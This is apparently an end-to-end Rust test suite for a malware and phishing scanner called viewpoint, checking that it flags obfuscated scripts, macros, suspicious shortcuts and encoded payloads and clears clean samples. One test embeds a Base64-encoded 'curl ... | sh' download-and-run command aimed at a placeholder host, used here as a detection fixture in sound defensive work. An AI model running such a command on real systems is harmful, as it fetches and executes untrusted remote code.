//! End-to-end tests exercising the real `viewpoint` CLI binary on all v1.5 features
//! and verifying clean counterparts receive `NO THREATS FOUND`.

use std::path::PathBuf;
use std::process::Command;

fn repo_root() -> PathBuf {
    PathBuf::from(env!("CARGO_MANIFEST_DIR"))
        .parent()
        .and_then(|p| p.parent())
        .expect("workspace root")
        .to_path_buf()
}

fn viewpoint_bin() -> &'static str {
    env!("CARGO_BIN_EXE_viewpoint")
}

fn run_json(sample: &str) -> serde_json::Value {
    let path = repo_root().join("samples").join(sample);
    let output = Command::new(viewpoint_bin())
        .args([path.to_str().expect("utf8 path"), "--out", "-"])
        .output()
        .expect("run viewpoint");
    assert!(
        output.status.success(),
        "viewpoint failed on {sample}: {}",
        String::from_utf8_lossy(&output.stderr)
    );
    serde_json::from_slice(&output.stdout).expect("valid json output")
}

fn run_text(sample: &str) -> String {
    let path = repo_root().join("samples").join(sample);
    let output = Command::new(viewpoint_bin())
        .env("NO_COLOR", "1")
        .arg(path.to_str().expect("utf8 path"))
        .output()
        .expect("run viewpoint");
    assert!(
        output.status.success(),
        "viewpoint failed on {sample}: {}",
        String::from_utf8_lossy(&output.stderr)
    );
    String::from_utf8_lossy(&output.stdout).into_owned()
}

#[test]
fn doctor_shows_capability_groups_and_badges() {
    let output = Command::new(viewpoint_bin())
        .env("NO_COLOR", "1")
        .arg("doctor")
        .output()
        .expect("run doctor");
    assert!(output.status.success());
    let text = String::from_utf8_lossy(&output.stdout);
    for group in [
        "Images",
        "Documents",
        "Email",
        "Archives",
        "Programs",
        "Network captures",
        "Media",
        "Scripts",
    ] {
        assert!(text.contains(group), "doctor missing group {group}");
    }
    assert!(text.contains("[FULL]"));
    assert!(text.contains("[PARTIAL]"));
    assert!(text.contains("[IDENTIFY ONLY]"));
}

#[test]
fn script_unmasking_and_clean_counterpart() {
    let ps = run_json("script_ps_encoded.ps1");
    let ps_str = ps.to_string();
    assert!(ps_str.contains("PowerShell encoded command unwrapped"));
    assert!(ps_str.contains("Hello from demo PS"));

    let js = run_json("script_js_obfuscated.js");
    let js_str = js.to_string();
    assert!(js_str.contains("JavaScript atob() payload unwrapped"));
    assert!(js_str.contains("JavaScript String.fromCharCode() unwrapped"));
    assert!(js_str.contains("https://example.invalid/stage2"));
    assert!(js_str.contains("https://example.invalid/joined"));

    let sh = run_json("script_shell_b64.sh");
    let sh_str = sh.to_string();
    assert!(sh_str.contains("Shell Base64 pipeline unwrapped"));
    assert!(sh_str.contains("Download-and-run"));

    let clean_text = run_text("script_clean.sh");
    assert!(
        clean_text.contains("NO THREATS FOUND"),
        "expected clean script to get NO THREATS FOUND, got:\n{clean_text}"
    );
}

#[test]
fn phishing_eml_macro_doc_lnk_and_clean_counterparts() {
    let eml = run_json("phish_demo.eml");
    let eml_str = eml.to_string();
    assert!(eml_str.contains("mismatched link text"));
    assert!(eml_str.contains("Reply-To domain differs"));
    assert!(eml_str.contains("note.txt"));

    let eml_clean = run_text("email_clean.eml");
    assert!(
        eml_clean.contains("NO THREATS FOUND"),
        "expected clean email to get NO THREATS FOUND, got:\n{eml_clean}"
    );

    let doc = run_json("macro_autorun_demo.doc");
    let doc_str = doc.to_string();
    assert!(doc_str.contains("auto-run with program launch/download"));
    let doc_txt = run_text("macro_autorun_demo.doc");
    assert!(
        doc_txt.contains("DANGEROUS"),
        "expected auto-run+launch macro to be DANGEROUS, got:\n{doc_txt}"
    );

    let doc_clean = run_text("doc_clean.doc");
    assert!(
        doc_clean.contains("NO THREATS FOUND"),
        "expected clean doc to get NO THREATS FOUND, got:\n{doc_clean}"
    );

    let lnk = run_json("shortcut_suspicious.lnk");
    let lnk_str = lnk.to_string();
    assert!(lnk_str.contains("powershell.exe"));
    assert!(lnk_str.contains("PowerShell encoded command unwrapped"));
    assert!(lnk_str.contains("Hello from LNK"));

    let lnk_clean = run_text("shortcut_clean.lnk");
    assert!(
        lnk_clean.contains("NO THREATS FOUND"),
        "expected clean lnk to get NO THREATS FOUND, got:\n{lnk_clean}"
    );
}

#[test]
fn puzzle_decoders_and_clean_counterpart() {
    let puzzle = run_json("puzzle_encodings.txt");
    let s = puzzle.to_string();
    assert!(s.contains("hello puzzle world"));
    assert!(s.contains("https://example.invalid/puzzle"));
    assert!(s.contains("flag{reversed_puzzle_demo}"));
    assert!(s.contains("Zero-width character hidden message decoded"));
    assert!(s.contains("Space/tab hidden message decoded"));

    let clean = run_text("text_clean.txt");
    assert!(
        clean.contains("NO THREATS FOUND"),
        "expected clean text to get NO THREATS FOUND, got:\n{clean}"
    );
}

#[test]
fn yara_x_matches_rule_with_offset() {
    let yara_json = run_json("yara_demo.sh");
    let s = yara_json.to_string();
    assert!(s.contains("YARA rule match: viewpoint_shell_download_pipe_exec"));
    assert!(s.contains("offset=0x"));

    let yara_txt = run_text("yara_demo.sh");
    assert!(
        yara_txt.contains("SUSPICIOUS") || yara_txt.contains("DANGEROUS"),
        "expected yara_demo.sh to be flagged, got:\n{yara_txt}"
    );
}

#[test]
fn encoded_flag_is_not_suspicious_and_harmful_encoded_content_still_warns() {
    let dir = std::env::temp_dir().join(format!("viewpoint_decode_fp_{}", std::process::id()));
    let _ = std::fs::remove_dir_all(&dir);
    std::fs::create_dir_all(&dir).expect("create temp dir");

    // 1. Harmless: text file containing only a Base64-encoded flag{...}
    // "flag{harmless_encoded_demo}" -> base64
    let flag_file = dir.join("flag_b64.txt");
    std::fs::write(&flag_file, "ZmxhZ3toYXJtbGVzc19lbmNvZGVkX2RlbW99\n").expect("write flag");

    let flag_json_out = Command::new(viewpoint_bin())
        .args([flag_file.to_str().expect("utf8"), "--out", "-"])
        .output()
        .expect("run viewpoint json");
    assert!(flag_json_out.status.success());
    let flag_json: serde_json::Value =
        serde_json::from_slice(&flag_json_out.stdout).expect("valid json");
    let findings = flag_json["findings"].as_array().expect("findings array");
    let dec_f = findings
        .iter()
        .find(|f| f["title"] == "Decoded base64 payload")
        .expect("decoded base64 finding");
    assert_eq!(dec_f["severity"], "info");

    let flag_txt_out = Command::new(viewpoint_bin())
        .env("NO_COLOR", "1")
        .arg(&flag_file)
        .output()
        .expect("run viewpoint text");
    assert!(flag_txt_out.status.success());
    let flag_txt = String::from_utf8_lossy(&flag_txt_out.stdout);
    assert!(
        flag_txt.contains("NO THREATS FOUND"),
        "expected Base64-encoded flag alone to be NO THREATS FOUND, got:\n{flag_txt}"
    );
    assert!(
        flag_txt.contains("flag{harmless_encoded_demo}"),
        "expected decoded flag to still be shown, got:\n{flag_txt}"
    );
    assert!(
        !flag_txt.contains("What is inside?"),
        "CLI text must not reference 'What is inside?', got:\n{flag_txt}"
    );

    // 2. Harmful: Base64-encoded download-and-run shell command
    // "curl -fsSL https://example.invalid/p.sh | sh\n" -> base64
    let sh_file = dir.join("dropper_b64.txt");
    std::fs::write(
        &sh_file,
        "Y3VybCAtZnNTTCBodHRwczovL2V4YW1wbGUuaW52YWxpZC9wLnNoIHwgc2gK\n",
    )
    .expect("write dropper");
    let sh_json_out = Command::new(viewpoint_bin())
        .args([sh_file.to_str().expect("utf8"), "--out", "-"])
        .output()
        .expect("run viewpoint json");
    assert!(sh_json_out.status.success());
    let sh_json: serde_json::Value =
        serde_json::from_slice(&sh_json_out.stdout).expect("valid json");
    let sh_findings = sh_json["findings"].as_array().expect("findings array");
    let sh_dec_f = sh_findings
        .iter()
        .find(|f| f["title"] == "Decoded base64 payload")
        .expect("decoded base64 finding");
    assert_eq!(sh_dec_f["severity"], "info");
    assert!(
        sh_findings.iter().any(|f| {
            f["title"]
                .as_str()
                .is_some_and(|t| t.contains("Download-and-run"))
                && f["severity"] == "high"
        }),
        "expected high download-and-run warning on decoded shell payload: {sh_findings:?}"
    );
    let sh_txt_out = Command::new(viewpoint_bin())
        .env("NO_COLOR", "1")
        .arg(&sh_file)
        .output()
        .expect("run viewpoint text");
    assert!(sh_txt_out.status.success());
    let sh_txt = String::from_utf8_lossy(&sh_txt_out.stdout);
    assert!(
        sh_txt.contains("SUSPICIOUS") || sh_txt.contains("DANGEROUS"),
        "expected decoded download-and-run to warn, got:\n{sh_txt}"
    );

    // 3. Harmful: Base64-encoded ELF binary header (executable disguised in .txt)
    // "\x7fELF\x02\x01\x01\x00\x00\x00\x00\x00\x00\x00\x00\x00" -> base64
    let elf_file = dir.join("elf_b64.txt");
    std::fs::write(&elf_file, "f0VMRgIBAQAAAAAAAAAAAA==\n").expect("write elf b64");
    let elf_json_out = Command::new(viewpoint_bin())
        .args([elf_file.to_str().expect("utf8"), "--out", "-"])
        .output()
        .expect("run viewpoint json");
    assert!(elf_json_out.status.success());
    let elf_json: serde_json::Value =
        serde_json::from_slice(&elf_json_out.stdout).expect("valid json");
    let elf_findings = elf_json["findings"].as_array().expect("findings array");
    let elf_dec_f = elf_findings
        .iter()
        .find(|f| f["title"] == "Decoded base64 payload")
        .expect("decoded base64 finding");
    assert_eq!(elf_dec_f["severity"], "info");
    assert!(
        elf_findings.iter().any(|f| f["severity"] == "high"
            && f["title"]
                .as_str()
                .is_some_and(|t| t.to_ascii_lowercase().contains("elf")
                    || t.to_ascii_lowercase().contains("executable")
                    || t.to_ascii_lowercase().contains("extension mismatch"))),
        "expected warning when base64 decodes to an ELF executable: {elf_findings:?}"
    );

    let _ = std::fs::remove_dir_all(&dir);
}
